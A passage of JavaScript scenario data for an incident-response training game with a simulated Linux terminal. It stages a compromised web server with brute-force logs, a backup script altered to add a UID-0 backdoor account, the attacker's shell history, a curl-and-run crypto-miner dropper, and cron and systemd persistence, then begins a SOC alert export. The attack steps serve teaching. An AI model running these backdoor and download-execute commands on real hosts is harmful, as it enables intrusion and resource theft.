/* 模擬終端機用的假主機（給 js/ext/terminal.js）
 *
 * 欄位：
 *   host / user / home / groups   主機名稱、登入的帳號、家目錄、帳號所屬群組（有 sudo 群組才能用 sudo）
 *   files    { 路徑: 字串 或 { c 內容, m 權限, o 擁有者, g 群組, d 修改時間, s 大小, ft file 指令的結果, sha 雜湊值, strs strings 的結果 } }
 *            資料夾寫 { dir: true, m, o, g }；沒寫的上層資料夾會自動補上（root 擁有、755）
 *   procs    行程清單（ps、top、kill 用）；sockets 網路連線（ss 用，pid 對應行程，行程被 kill 後連線也會消失）
 *   services systemd 服務；cron 各帳號的排程；last、w、uname 等指令直接給輸出
 *
 * 權限照 rwx 真的判斷：讀者是 an（一般使用者，在 sudo、adm 群組），讀 /etc/shadow、/root 要加 sudo。
 * IP 一律用文件專用的範圍（203.0.113.x、198.51.100.x、192.0.2.x），網域用 .example，不會指到真的主機。
 *
 * 故事時間軸（路線 4：地下機房）
 *   11/24（二）03:14  攻擊者從 203.0.113.45 暴力猜中 test 帳號的密碼，發現 /opt/scripts/backup.sh 是 777，在裡面加了兩行
 *   11/25（三）02:00  root 的排程照常執行 backup.sh，順便替攻擊者開了 UID 0 的 backup2
 *   11/26（四）01:47  backup2 從 198.51.100.77 登入，放挖礦程式、加排程、加服務、加 SSH 金鑰；02:03 開始挖礦，CPU 100%
 *   11/26（四）09:01  小安登入調查（第 101–103 關）；中午把挖礦程式 kill 掉
 *   11/27（五）04:00  排程把挖礦程式叫回來；09:05 小安再登入（第 104 關，主機 web01-day2）
 */
window.TERM_MACHINES = window.TERM_MACHINES || {};

(function () {
  const D = (c, o) => Object.assign({ c }, o || {});
  const LOG = { o: 'syslog', g: 'adm', m: '-rw-r-----' };

  const passwd = [
    'root:x:0:0:root:/root:/bin/bash',
    'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
    'bin:x:2:2:bin:/bin:/usr/sbin/nologin',
    'sys:x:3:3:sys:/dev:/usr/sbin/nologin',
    'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
    'syslog:x:104:110::/home/syslog:/usr/sbin/nologin',
    'sshd:x:110:65534::/run/sshd:/usr/sbin/nologin',
    'mysql:x:111:116:MySQL Server,,,:/nonexistent:/bin/false',
    'zhe:x:1000:1000:A-Zhe:/home/zhe:/bin/bash',
    'test:x:1001:1001:test:/home/test:/bin/bash',
    'an:x:1002:1002:Xiao An:/home/an:/bin/bash',
    'backup2:x:0:0::/home/backup2:/bin/bash'
  ].join('\n');

  const shadow = [
    'root:*:20410:0:99999:7:::',
    'daemon:*:20410:0:99999:7:::',
    'bin:*:20410:0:99999:7:::',
    'sys:*:20410:0:99999:7:::',
    'www-data:*:20410:0:99999:7:::',
    'syslog:*:20410:0:99999:7:::',
    'sshd:*:20410:0:99999:7:::',
    'mysql:!:20410:0:99999:7:::',
    'zhe:$y$j9T$Qm3rV8kXo1bN$5fJ2wLk9uTq0pZs7cYh3aEr6dGm1nVb8xKi4oPl2sU0:20680:0:99999:7:::',
    'test:$y$j9T$Fh1aZ0cT2pLq$Wn4kQ8rY6tVb3mXs9dJe1uHo5gCf7iLp0aZx2wSv8Kq:17970:0:99999:7:::',
    'an:$y$j9T$7KdP2sLw9eXr$Hq5tYb8nMv1cZx4kJr7uWe2oPa9sDf3gLh6iQn0mBt5:20760:0:99999:7:::',
    'backup2:$y$j9T$Zp0wR5tN8kQa$Lm2xCv7bNq4zWs1eRt9yUi6oPk3jHg8fDs5aQw0eRt7:20782:0:99999:7:::'
  ].join('\n');

  const group = [
    'root:x:0:', 'adm:x:4:syslog,zhe,an', 'sudo:x:27:zhe,an', 'www-data:x:33:', 'shadow:x:42:',
    'syslog:x:110:', 'mysql:x:116:', 'zhe:x:1000:', 'test:x:1001:', 'an:x:1002:'
  ].join('\n');

  const authLog = [
    'Nov 23 17:40:02 web01 sshd[1822]: Accepted publickey for zhe from 10.0.0.12 port 50211 ssh2: ED25519 SHA256:a8Kq2...',
    'Nov 23 17:40:02 web01 sshd[1822]: pam_unix(sshd:session): session opened for user zhe(uid=1000) by (uid=0)',
    'Nov 23 18:05:40 web01 sshd[1822]: pam_unix(sshd:session): session closed for user zhe',
    'Nov 24 03:11:58 web01 sshd[2101]: Invalid user admin from 203.0.113.45 port 51100',
    'Nov 24 03:12:01 web01 sshd[2101]: Failed password for invalid user admin from 203.0.113.45 port 51100 ssh2',
    'Nov 24 03:12:09 web01 sshd[2109]: Invalid user oracle from 203.0.113.45 port 51118',
    'Nov 24 03:12:12 web01 sshd[2109]: Failed password for invalid user oracle from 203.0.113.45 port 51118 ssh2',
    'Nov 24 03:12:40 web01 sshd[2122]: Failed password for root from 203.0.113.45 port 51160 ssh2',
    'Nov 24 03:12:47 web01 sshd[2122]: Failed password for root from 203.0.113.45 port 51160 ssh2',
    'Nov 24 03:13:02 web01 sshd[2140]: Invalid user ubuntu from 203.0.113.45 port 51203',
    'Nov 24 03:13:05 web01 sshd[2140]: Failed password for invalid user ubuntu from 203.0.113.45 port 51203 ssh2',
    'Nov 24 03:13:40 web01 sshd[2170]: Failed password for test from 203.0.113.45 port 51290 ssh2',
    'Nov 24 03:13:51 web01 sshd[2170]: Failed password for test from 203.0.113.45 port 51290 ssh2',
    'Nov 24 03:14:22 web01 sshd[2188]: Accepted password for test from 203.0.113.45 port 51340 ssh2',
    'Nov 24 03:14:22 web01 sshd[2188]: pam_unix(sshd:session): session opened for user test(uid=1001) by (uid=0)',
    'Nov 24 03:31:05 web01 sshd[2188]: pam_unix(sshd:session): session closed for user test',
    'Nov 25 02:00:01 web01 CRON[2551]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)',
    'Nov 25 02:00:02 web01 useradd[2560]: new user: name=backup2, UID=0, GID=0, home=/home/backup2, shell=/bin/bash, from=none',
    'Nov 25 02:00:02 web01 chpasswd[2563]: pam_unix(chpasswd:chauthtok): password changed for backup2',
    'Nov 25 02:00:03 web01 CRON[2551]: pam_unix(cron:session): session closed for user root',
    'Nov 26 01:47:13 web01 sshd[3990]: Accepted password for backup2 from 198.51.100.77 port 40022 ssh2',
    'Nov 26 01:47:13 web01 sshd[3990]: pam_unix(sshd:session): session opened for user backup2(uid=0) by (uid=0)',
    'Nov 26 02:05:40 web01 sshd[3990]: pam_unix(sshd:session): session closed for user backup2',
    'Nov 26 09:01:13 web01 sshd[3301]: Accepted publickey for an from 10.0.0.15 port 52088 ssh2: ED25519 SHA256:Tz7m1...',
    'Nov 26 09:01:13 web01 sshd[3301]: pam_unix(sshd:session): session opened for user an(uid=1002) by (uid=0)'
  ].join('\n');

  const syslog = [
    'Nov 25 02:00:01 web01 CRON[2552]: (root) CMD (/opt/scripts/backup.sh)',
    'Nov 25 06:25:01 web01 CRON[2702]: (root) CMD (test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily)',
    'Nov 26 01:58:30 web01 systemd[1]: Reloading.',
    'Nov 26 02:00:01 web01 CRON[4001]: (root) CMD (/opt/scripts/backup.sh)',
    'Nov 26 02:03:10 web01 systemd[1]: Starting Kernel Worker Daemon...',
    'Nov 26 02:03:10 web01 systemd[1]: Finished Kernel Worker Daemon.',
    'Nov 26 04:00:01 web01 CRON[4310]: (root) CMD (/var/tmp/.update.sh >/dev/null 2>&1)',
    'Nov 26 06:25:01 web01 CRON[4402]: (root) CMD (test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily)'
  ].join('\n');

  const errorLog = [
    '2026/11/25 14:20:11 [error] 703#703: *88120 open() "/var/www/shop/favicon.ico" failed (2: No such file or directory), client: 203.0.113.81, server: shop.example',
    '2026/11/25 20:41:37 [warn] 703#703: *90233 an upstream response is buffered to a temporary file, client: 203.0.113.19, server: shop.example',
    '2026/11/26 02:07:52 [error] 703#703: *91102 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.140, server: shop.example, request: "GET / HTTP/1.1"',
    '2026/11/26 02:31:09 [error] 703#703: *91140 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.62, server: shop.example, request: "GET /products HTTP/1.1"',
    '2026/11/26 03:15:44 [error] 703#703: *91203 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.7, server: shop.example, request: "GET / HTTP/1.1"',
    '2026/11/26 05:02:18 [error] 703#703: *91388 open() "/var/www/shop/robots.txt" failed (2: No such file or directory), client: 203.0.113.99, server: shop.example',
    '2026/11/26 06:48:30 [error] 703#703: *91540 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.140, server: shop.example, request: "POST /cart HTTP/1.1"',
    '2026/11/26 07:20:02 [error] 703#703: *91622 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.55, server: shop.example, request: "GET /products/12 HTTP/1.1"',
    '2026/11/26 07:58:41 [error] 703#703: *91701 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.21, server: shop.example, request: "GET / HTTP/1.1"',
    '2026/11/26 08:12:15 [error] 703#703: *91755 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.140, server: shop.example, request: "POST /checkout HTTP/1.1"',
    '2026/11/26 08:40:27 [error] 703#703: *91810 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.33, server: shop.example, request: "GET /products HTTP/1.1"',
    '2026/11/26 08:55:03 [error] 703#703: *91866 upstream timed out (110: Connection timed out) while reading response header from upstream, client: 203.0.113.62, server: shop.example, request: "GET / HTTP/1.1"'
  ].join('\n');

  const accessLog = [
    '203.0.113.140 - - [26/Nov/2026:08:12:15 +0800] "POST /checkout HTTP/1.1" 504 167 "-" "Mozilla/5.0 (iPhone)"',
    '203.0.113.33 - - [26/Nov/2026:08:40:27 +0800] "GET /products HTTP/1.1" 504 167 "-" "Mozilla/5.0 (Windows NT 10.0)"',
    '203.0.113.62 - - [26/Nov/2026:08:55:03 +0800] "GET / HTTP/1.1" 504 167 "-" "Mozilla/5.0 (Macintosh)"',
    '203.0.113.88 - - [26/Nov/2026:08:58:40 +0800] "GET /about HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (Android 14)"'
  ].join('\n');

  const backupSh = [
    '#!/bin/bash',
    '# 每天凌晨兩點備份網站資料庫（上一家廠商寫的）',
    'mysqldump shop > /var/backups/shop-$(date +%F).sql',
    'useradd -o -u 0 -g 0 -M -d /home/backup2 -s /bin/bash backup2 2>/dev/null',
    "echo 'backup2:Summer2026!' | chpasswd"
  ].join('\n');

  const updateSh = [
    '#!/bin/bash',
    'if ! pgrep -x kworkerd > /dev/null; then',
    '  mkdir -p /tmp/.x',
    '  curl -s http://198.51.100.77/k -o /tmp/.x/kworkerd',
    '  chmod +x /tmp/.x/kworkerd',
    '  /tmp/.x/kworkerd -c /tmp/.x/config.json &',
    'fi'
  ].join('\n');

  const testHistory = [
    'id', 'sudo -l', 'uname -a', 'find / -perm -o+w -type f 2>/dev/null', 'ls -l /opt/scripts/backup.sh',
    'cat /etc/crontab',
    "echo 'useradd -o -u 0 -g 0 -M -d /home/backup2 -s /bin/bash backup2 2>/dev/null' >> /opt/scripts/backup.sh",
    "echo \"echo 'backup2:Summer2026!' | chpasswd\" >> /opt/scripts/backup.sh",
    'exit'
  ].join('\n');

  const minerBin = '\u007fELF\u0002\u0001\u0001\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0000\u0002\u0000>\u0000\u0001\u0000\u0000\u0000 ï@\u0000\u0000\u0000\u0000\u0000@\u0000\u0000\u0000\u0000\u0000\u0000\u0000è\u0013%\u0000\u0000\u0000\u0000\u0000UPX!¬\u0011\u000e\u0016\u0000\u0000\u0000\u0000';

  const base = {
    host: 'web01', user: 'an', home: '/home/an', groups: ['an', 'adm', 'sudo'],
    date0: 'Nov 18 10:00', now: 'Thu Nov 26 09:12:44 CST 2026', nowShort: 'Nov 26 09:12',
    motd: 'Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-91-generic x86_64)\n\nLast login: Mon Nov 23 17:45:10 2026 from 10.0.0.15',
    uname: 'Linux web01 5.15.0-91-generic #101-Ubuntu SMP Tue Nov 14 13:30:08 UTC 2023 x86_64 x86_64 x86_64 GNU/Linux',
    uptime: ' 09:12:44 up 8 days, 23:10,  1 user,  load average: 1.98, 1.97, 1.95',
    ids: { an: 'uid=1002(an) gid=1002(an) groups=1002(an),4(adm),27(sudo)', zhe: 'uid=1000(zhe) gid=1000(zhe) groups=1000(zhe),4(adm),27(sudo)',
      test: 'uid=1001(test) gid=1001(test) groups=1001(test)', backup2: 'uid=0(root) gid=0(root) groups=0(root)', root: 'uid=0(root) gid=0(root) groups=0(root)' },
    sudoL: 'Matching Defaults entries for an on web01:\n    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\n\nUser an may run the following commands on web01:\n    (ALL : ALL) ALL',
    w: ' 09:12:44 up 8 days, 23:10,  1 user,  load average: 1.98, 1.97, 1.95\nUSER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT\nan       pts/0    10.0.0.15        09:01    0.00s  0.02s  0.00s w',
    last: [
      'an       pts/0        10.0.0.15        Thu Nov 26 09:01   still logged in',
      'backup2  pts/1        198.51.100.77    Thu Nov 26 01:47 - 02:05  (00:18)',
      'test     pts/0        203.0.113.45     Tue Nov 24 03:14 - 03:31  (00:16)',
      'zhe      pts/0        10.0.0.12        Mon Nov 23 17:40 - 18:05  (00:25)',
      'an       pts/0        10.0.0.15        Mon Nov 23 17:45 - 17:58  (00:13)',
      'reboot   system boot  5.15.0-91-generic Tue Nov 17 10:02   still running',
      '',
      'wtmp begins Tue Nov 17 10:02:11 2026'
    ].join('\n'),
    topHead: 'top - 09:12:44 up 8 days, 23:10,  1 user,  load average: 1.98, 1.97, 1.95\nTasks: {TASKS} total,   2 running, 108 sleeping,   0 stopped,   0 zombie\n%Cpu(s): {CPU} us,  0.6 sy,  0.0 ni, {IDLE} id,  0.0 wa,  0.0 hi,  0.1 si,  0.0 st\nMiB Mem :   3923.4 total,    612.0 free,   1980.2 used,   1331.2 buff/cache',

    files: {
      /* ---------- an 的家 ---------- */
      '/home': { dir: true },
      '/home/an': { dir: true, o: 'an', m: 'drwxr-x---' },
      '/home/an/note.txt': D('小安：\n官網主機 web01 從凌晨兩點開始 CPU 一直 100%，網站慢到客人在罵。\n這次你自己查，我在旁邊，卡住再叫我。\n先用 ls、cat 熟悉一下環境。紀錄都在 /var/log。\n—— 阿哲', { o: 'an', d: 'Nov 26 08:50' }),
      '/home/an/.bash_history': D('ls\ncd /var/www/shop\nls -l\nexit', { o: 'an', m: '-rw-------' }),
      '/home/an/.bashrc': D('# ~/.bashrc: executed by bash(1) for non-login shells.\nalias ll=\'ls -alF\'', { o: 'an' }),
      '/home/an/.ssh': { dir: true, o: 'an', m: 'drwx------' },
      '/home/an/.ssh/authorized_keys': D('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGq7Tz7m1Xs9KdLw0an an@yamaneko-laptop', { o: 'an', m: '-rw-------' }),
      '/home/zhe': { dir: true, o: 'zhe', m: 'drwxr-x---' },
      '/home/zhe/todo.txt': D('- 把 test 帳號砍掉（上一家廠商留下來的）\n- 檢查 /opt/scripts 的權限', { o: 'zhe', d: 'Oct 02 18:20' }),
      '/home/test': { dir: true, o: 'test', m: 'drwxr-x---', d: 'Mar 15  2019' },
      '/home/test/.bash_history': D(testHistory, { o: 'test', m: '-rw-------', d: 'Nov 24 03:31' }),

      /* ---------- 系統設定 ---------- */
      '/etc/hostname': 'web01',
      '/etc/os-release': 'PRETTY_NAME="Ubuntu 22.04.4 LTS"\nNAME="Ubuntu"\nVERSION_ID="22.04"',
      '/etc/hosts': '127.0.0.1 localhost\n10.0.0.20 web01 shop.example',
      '/etc/passwd': D(passwd, { d: 'Nov 25 02:00' }),
      '/etc/shadow': D(shadow, { g: 'shadow', m: '-rw-r-----', d: 'Nov 25 02:00' }),
      '/etc/group': D(group, { d: 'Nov 25 02:00' }),
      '/etc/sudoers': D('Defaults\tenv_reset\nroot\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL', { m: '-r--r-----' }),
      '/etc/crontab': D('SHELL=/bin/sh\n# m h dom mon dow user  command\n17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n25 6    * * *   root    test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily\n0  2    * * *   root    /opt/scripts/backup.sh', { d: 'Mar 15  2019' }),
      '/etc/ssh/sshd_config': D('Port 22\nPermitRootLogin yes\nPasswordAuthentication yes\nPubkeyAuthentication yes\nUsePAM yes', { d: 'Mar 15  2019' }),
      '/etc/systemd/system/kworkerd.service': D('[Unit]\nDescription=Kernel Worker Daemon\nAfter=network.target\n\n[Service]\nType=oneshot\nRemainAfterExit=yes\nExecStart=/var/tmp/.update.sh\n\n[Install]\nWantedBy=multi-user.target', { d: 'Nov 26 01:58' }),
      '/etc/systemd/system/multi-user.target.wants': { dir: true },
      '/etc/systemd/system/multi-user.target.wants/kworkerd.service': D('（連結到 /etc/systemd/system/kworkerd.service）', { m: 'lrwxrwxrwx', d: 'Nov 26 01:58' }),

      /* ---------- 紀錄 ---------- */
      '/var/log/auth.log': D(authLog, Object.assign({ d: 'Nov 26 09:01' }, LOG)),
      '/var/log/syslog': D(syslog, Object.assign({ d: 'Nov 26 06:25' }, LOG)),
      '/var/log/kern.log': D('Nov 17 10:02:11 web01 kernel: [    0.000000] Linux version 5.15.0-91-generic\nNov 17 10:02:12 web01 kernel: [    1.204410] EXT4-fs (sda1): mounted filesystem with ordered data mode', Object.assign({ d: 'Nov 17 10:02' }, LOG)),
      '/var/log/nginx': { dir: true },
      '/var/log/nginx/error.log': D(errorLog, { o: 'www-data', g: 'adm', m: '-rw-r-----', d: 'Nov 26 08:55' }),
      '/var/log/nginx/access.log': D(accessLog, { o: 'www-data', g: 'adm', m: '-rw-r-----', d: 'Nov 26 08:58' }),

      /* ---------- 網站和備份 ---------- */
      '/var/www/shop': { dir: true, o: 'www-data' },
      '/var/www/shop/index.php': D('<?php require "config.php"; /* 山貓烘焙線上訂購 */', { o: 'www-data' }),
      '/var/www/shop/config.php': D('<?php $db_pass = "（只有 www-data 讀得到）";', { o: 'www-data', g: 'www-data', m: '-rw-r-----' }),
      '/var/backups/shop-2026-11-25.sql': D('-- MySQL dump', { s: 18874368, d: 'Nov 25 02:00' }),
      '/var/backups/shop-2026-11-26.sql': D('-- MySQL dump', { s: 18890240, d: 'Nov 26 02:00' }),
      '/opt/scripts/backup.sh': D(backupSh, { m: '-rwxrwxrwx', d: 'Nov 24 03:22' }),

      /* ---------- 入侵者留下的東西 ---------- */
      '/tmp': { dir: true, m: 'drwxrwxrwt' },
      '/tmp/systemd-private-1f3a-nginx.service-Hk2pQ': { dir: true, m: 'drwx------' },
      '/tmp/.x': { dir: true, d: 'Nov 26 02:02' },
      '/tmp/.x/kworkerd': D(minerBin, { m: '-rwxr-xr-x', s: 2456120, d: 'Nov 26 02:02', ft: 'ELF 64-bit LSB executable, x86-64, statically linked, no section header',
        sha: '9f2c4e1ab07d63c58e14f0a2b9d7c3e6f18a5b40c2d9e7f61a3b8c05d4e2f917',
        strs: 'UPX!\n$Info: This file is packed with the UPX executable packer $\nstratum+tcp://\npool.coinmine.example:3333\nxmrig\ncpu-max-threads-hint\ndonate-level' }),
      '/tmp/.x/config.json': D('{\n  "pools": [ { "url": "pool.coinmine.example:3333", "user": "48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD" } ],\n  "cpu": { "max-threads-hint": 100 }\n}', { d: 'Nov 26 02:02' }),
      '/var/tmp': { dir: true, m: 'drwxrwxrwt' },
      '/var/tmp/.update.sh': D(updateSh, { m: '-rwxr-xr-x', d: 'Nov 26 01:56' }),
      '/root': { dir: true, m: 'drwx------' },
      '/root/.ssh': { dir: true, m: 'drwx------' },
      '/root/.ssh/authorized_keys': D('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK9xq3Lm7vR2pW8cT0yZb5nJ4sF1dH6gE2aQ x@vps-77', { m: '-rw-------', d: 'Nov 26 01:55' })
    },

    procs: [
      { u: 'root', pid: 1, ppid: 0, cpu: 0.0, mem: 0.3, vsz: 167744, rss: 12340, tty: '?', stat: 'Ss', start: 'Nov17', time: '0:09', comm: 'systemd', cmd: '/sbin/init' },
      { u: 'root', pid: 15, ppid: 2, cpu: 0.0, mem: 0.0, vsz: 0, rss: 0, tty: '?', stat: 'I', start: 'Nov17', time: '0:00', comm: 'kworker/0:1-events', cmd: '[kworker/0:1-events]' },
      { u: 'root', pid: 412, ppid: 1, cpu: 0.0, mem: 0.2, vsz: 15432, rss: 8800, tty: '?', stat: 'Ss', start: 'Nov17', time: '0:00', comm: 'sshd', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups' },
      { u: 'root', pid: 530, ppid: 1, cpu: 0.0, mem: 0.1, vsz: 6896, rss: 2900, tty: '?', stat: 'Ss', start: 'Nov17', time: '0:02', comm: 'cron', cmd: '/usr/sbin/cron -f -P' },
      { u: 'mysql', pid: 611, ppid: 1, cpu: 0.8, mem: 9.8, vsz: 1782340, rss: 398000, tty: '?', stat: 'Ssl', start: 'Nov17', time: '52:10', comm: 'mysqld', cmd: '/usr/sbin/mysqld' },
      { u: 'root', pid: 702, ppid: 1, cpu: 0.0, mem: 0.1, vsz: 55220, rss: 1600, tty: '?', stat: 'Ss', start: 'Nov17', time: '0:00', comm: 'nginx', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;' },
      { u: 'www-data', pid: 703, ppid: 702, cpu: 0.4, mem: 0.3, vsz: 56004, rss: 12008, tty: '?', stat: 'S', start: 'Nov17', time: '30:11', comm: 'nginx', cmd: 'nginx: worker process' },
      { u: 'www-data', pid: 820, ppid: 1, cpu: 0.3, mem: 2.1, vsz: 210440, rss: 84020, tty: '?', stat: 'S', start: 'Nov17', time: '12:44', comm: 'php-fpm8.1', cmd: 'php-fpm: pool www' },
      { u: 'root', pid: 4242, ppid: 1, cpu: 98.7, mem: 2.4, vsz: 2456000, rss: 98012, tty: '?', stat: 'Ssl', start: '02:03', time: '412:55', comm: 'kworkerd', cmd: '/tmp/.x/kworkerd -c /tmp/.x/config.json' },
      { u: 'an', pid: 3302, ppid: 3301, cpu: 0.0, mem: 0.1, vsz: 10120, rss: 5300, tty: 'pts/0', stat: 'Ss', start: '09:01', time: '0:00', comm: 'bash', cmd: '-bash' }
    ],
    sockets: [
      { proto: 'tcp', st: 'LISTEN', local: '0.0.0.0:22', peer: '0.0.0.0:*', pid: 412, sq: 128 },
      { proto: 'tcp', st: 'LISTEN', local: '0.0.0.0:80', peer: '0.0.0.0:*', pid: 702, sq: 511, fd: 6 },
      { proto: 'tcp', st: 'LISTEN', local: '0.0.0.0:443', peer: '0.0.0.0:*', pid: 702, sq: 511, fd: 7 },
      { proto: 'tcp', st: 'LISTEN', local: '127.0.0.1:3306', peer: '0.0.0.0:*', pid: 611, sq: 151, fd: 21 },
      { proto: 'tcp', st: 'ESTAB', local: '10.0.0.20:22', peer: '10.0.0.15:52088', pid: 412, fd: 4 },
      { proto: 'tcp', st: 'ESTAB', local: '10.0.0.20:443', peer: '203.0.113.88:61234', pid: 703, fd: 12 },
      { proto: 'tcp', st: 'ESTAB', local: '10.0.0.20:48812', peer: '192.0.2.66:3333', pid: 4242, fd: 9 }
    ],
    services: {
      ssh: { desc: 'OpenBSD Secure Shell server', unit: '/lib/systemd/system/ssh.service', enabled: 'enabled', active: 'active (running)', since: 'Tue 2026-11-17 10:02:15 CST; 8 days ago' },
      nginx: { desc: 'A high performance web server and a reverse proxy server', unit: '/lib/systemd/system/nginx.service', enabled: 'enabled', active: 'active (running)', since: 'Tue 2026-11-17 10:02:16 CST; 8 days ago' },
      mysql: { desc: 'MySQL Community Server', unit: '/lib/systemd/system/mysql.service', enabled: 'enabled', active: 'active (running)', since: 'Tue 2026-11-17 10:02:18 CST; 8 days ago' },
      cron: { desc: 'Regular background program processing daemon', unit: '/lib/systemd/system/cron.service', enabled: 'enabled', active: 'active (running)', since: 'Tue 2026-11-17 10:02:15 CST; 8 days ago' },
      kworkerd: { desc: 'Kernel Worker Daemon', unit: '/etc/systemd/system/kworkerd.service', enabled: 'enabled', active: 'active (exited)', since: 'Thu 2026-11-26 02:03:10 CST; 7h ago',
        extra: '    Process: 4238 ExecStart=/var/tmp/.update.sh (code=exited, status=0/SUCCESS)\n   Main PID: 4238 (code=exited, status=0/SUCCESS)' }
    },
    cron: {
      root: '# m h  dom mon dow   command\n0 4 * * * /var/tmp/.update.sh >/dev/null 2>&1\n@reboot /var/tmp/.update.sh >/dev/null 2>&1'
    }
  };

  window.TERM_MACHINES.web01 = base;

  /* 隔天早上（第 104 關）：昨天中午 kill 掉的挖礦程式，凌晨四點被排程叫回來了 */
  const day2 = JSON.parse(JSON.stringify(base));
  Object.assign(day2, {
    now: 'Fri Nov 27 09:05:31 CST 2026', nowShort: 'Nov 27 09:05',
    motd: 'Welcome to Ubuntu 22.04.4 LTS (GNU/Linux 5.15.0-91-generic x86_64)\n\nLast login: Thu Nov 26 09:01:13 2026 from 10.0.0.15',
    uptime: ' 09:05:31 up 9 days, 23:03,  1 user,  load average: 1.97, 1.92, 1.60',
    topHead: day2.topHead.replace('09:12:44 up 8 days, 23:10', '09:05:31 up 9 days, 23:03').replace('1.98, 1.97, 1.95', '1.97, 1.92, 1.60')
  });
  day2.last = 'an       pts/0        10.0.0.15        Fri Nov 27 09:05   still logged in\n' + base.last.replace('still logged in', '- 12:40  (03:39)');
  const f2 = day2.files;
  f2['/var/log/syslog'].c += '\nNov 26 12:31:02 web01 sudo:       an : TTY=pts/0 ; PWD=/home/an ; USER=root ; COMMAND=/usr/bin/kill 4242\nNov 27 04:00:01 web01 CRON[5101]: (root) CMD (/var/tmp/.update.sh >/dev/null 2>&1)';
  f2['/var/log/auth.log'].c += '\nNov 26 12:40:55 web01 sshd[3301]: pam_unix(sshd:session): session closed for user an\nNov 27 09:05:31 web01 sshd[5230]: Accepted publickey for an from 10.0.0.15 port 52311 ssh2: ED25519 SHA256:Tz7m1...';
  f2['/home/an/evidence'] = { dir: true, o: 'an', d: 'Nov 26 12:20' };
  f2['/home/an/evidence/ps.txt'] = D('USER       PID %CPU %MEM     VSZ    RSS TTY      STAT START    TIME COMMAND\nroot      4242 98.7  2.4 2456000  98012 ?        Ssl  02:03  412:55 /tmp/.x/kworkerd -c /tmp/.x/config.json', { o: 'an', m: '-rw-rw-r--', d: 'Nov 26 12:21' });
  f2['/home/an/evidence/ss.txt'] = D('ESTAB      0      0      10.0.0.20:48812       192.0.2.66:3333  users:(("kworkerd",pid=4242,fd=9))', { o: 'an', m: '-rw-rw-r--', d: 'Nov 26 12:22' });
  f2['/home/an/evidence/kworkerd.sha256'] = D('9f2c4e1ab07d63c58e14f0a2b9d7c3e6f18a5b40c2d9e7f61a3b8c05d4e2f917  /tmp/.x/kworkerd', { o: 'an', m: '-rw-rw-r--', d: 'Nov 26 12:23' });
  f2['/tmp/.x/kworkerd'].d = 'Nov 27 04:00';
  const miner = day2.procs.find((p) => p.comm === 'kworkerd');
  Object.assign(miner, { pid: 5120, start: '04:00', time: '301:12' });
  day2.sockets.find((s) => s.pid === 4242).pid = 5120;
  day2.sockets.find((s) => s.peer === '10.0.0.15:52088').peer = '10.0.0.15:52311';
  day2.services.kworkerd.since = 'Thu 2026-11-26 02:03:10 CST; 1 day 7h ago';
  window.TERM_MACHINES['web01-day2'] = day2;
})();

/* ================= soc01：SOC 匯出資料的分析主機（路線 5 用） =================
 * 時間軸（路線 5：監控塔）
 *   12/07（一）03:02–03:10  有人從 198.51.100.23 對美玲電腦的遠端桌面猜密碼，03:10 用 mei 帳號登入成功
 *   03:12 建立 support 帳號並加進 Administrators；03:15 用 support 登入；03:31 清除稽核紀錄
 *   紀錄在清除前已經即時送到 SIEM，所以 soc01 上還查得到
 *   12/08（二）門市電腦收到「發票系統更新」的釣魚信，EDR 隔離了附件（第 203 關）
 */
(function () {
  const D = (c, o) => Object.assign({ c }, o || {});
  const pad2 = (n) => String(n).padStart(2, '0');

  /* 300 筆告警：每次產生的內容都一樣（不用亂數），數字才對得上課文 */
  const rows = ['time,severity,rule,host,src,status'];
  const add = (n, sev, rule, host, src, startMin, step) => {
    for (let i = 0; i < n; i++) {
      const t = startMin + i * step, h = Math.floor(t / 60) % 9, mi = t % 60;
      rows.push(`2026-12-07 ${pad2(h)}:${pad2(mi)},${sev},${rule},${typeof host === 'function' ? host(i) : host},${typeof src === 'function' ? src(i) : src},new`);
    }
  };
  add(180, 'low', 'Inbound port scan blocked', 'fw01', (i) => `203.0.113.${(i * 7) % 250 + 2}`, 0, 3);
  add(60, 'low', 'Single failed login', (i) => ['web01', 'mail01', 'pos-01'][i % 3], (i) => `10.0.1.${(i * 5) % 60 + 10}`, 1, 9);
  add(30, 'medium', 'Multiple failed logins', (i) => ['mail01', 'web01'][i % 2], (i) => `203.0.113.${(i * 11) % 250 + 3}`, 2, 17);
  add(19, 'medium', 'Outdated TLS version', 'pos-01', '10.0.2.15', 5, 28);
  add(6, 'high', 'Brute force >20 failed logins', 'mei-pc', '198.51.100.23', 182, 1);
  add(3, 'high', 'Malicious domain DNS query', 'store-02', '10.0.3.21', 400, 30);
  rows.push('2026-12-07 03:10,critical,RDP logon success from foreign IP,mei-pc,198.51.100.23,new');
  rows.push('2026-12-07 03:12,critical,New local admin account created,mei-pc,198.51.100.23,new');
